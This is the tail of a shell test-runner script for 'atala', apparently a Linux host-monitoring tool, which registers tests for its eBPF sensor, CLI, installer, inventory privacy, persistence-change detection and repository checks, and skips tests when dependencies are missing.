if have qemu-system-x86_64 && have cpio && [[ -r /dev/kvm && -w /dev/kvm ]] && [[ -x "${ROOT}/target/debug/atala-sensor" ]]; then
  t "test-sensor-vm.sh --dry-run boots nothing and plans an isolated guest" test_sensor_vm_dry_run
else
  skip "test-sensor-vm.sh --dry-run" "needs qemu, cpio, usable /dev/kvm and a built atala-sensor"
fi
if have cargo; then
  t "atala CLI builds" test_cli_build
  t "atala config validate accepts the example and rejects invalid privacy settings" test_cli_config_validate
  t "atala config init writes a private example and never replaces a file without --force; path and show" test_cli_config_init_path_show
  t "install.sh stages a complete installation, keeps sensor.env and uninstalls by manifest" test_installer_destdir_roundtrip
  t "install.sh --dry-run changes nothing; invalid usage exits 2" test_installer_dry_run_and_usage
  t "atala status/health report inactive monitoring honestly" test_cli_status_and_health
  if have python3; then
    t "atala events collect stores synthetic sensor events, drop counters and escapes output" test_cli_events_collect_with_synthetic_sensor
  else
    skip "atala events collect end-to-end" "python3 not installed"
  fi
  t "measure-ingest.sh accounts for every synthetic event, drops included" test_ingest_accounts_every_event
  t "atala-sensor probe works unprivileged; run refuses without the eBPF object" test_sensor_probe_and_refusal
  t "atala uses exit 2 for usage errors" test_cli_usage_exit_codes
  t "atala inventory --json reports every source with explicit coverage" test_cli_inventory_json
  t "atala inventory never stores or prints command-line arguments" test_cli_inventory_excludes_command_lines
  t "atala inventory snapshot stores private files and a single baseline" test_cli_snapshots_private_and_baseline
  t "atala reconcile records persistence, SSH key and executable changes without contents" test_cli_reconcile_detects_persistence_changes
  t "atala detect raises explained, deduplicated alerts and honours the allowlist" test_cli_detect_raises_explained_alerts
  t "atala rules disable/enable, alert filters, diagnostics (redacted) and notifications" test_cli_rules_filters_diagnostics_notifications
else
  skip "atala CLI end-to-end tests" "cargo not installed"
fi
t "security-checks.sh passes on the repository" test_security_checks
t "check-units.sh: units verify, exposure within thresholds, hardening policy holds" test_check_units
t "check-repo.sh passes on the repository" test_check_repo
t "lint.sh --shell-only passes" test_lint_shell_syntax
printf '1..%d\n' "${n}"

((failed == 0))
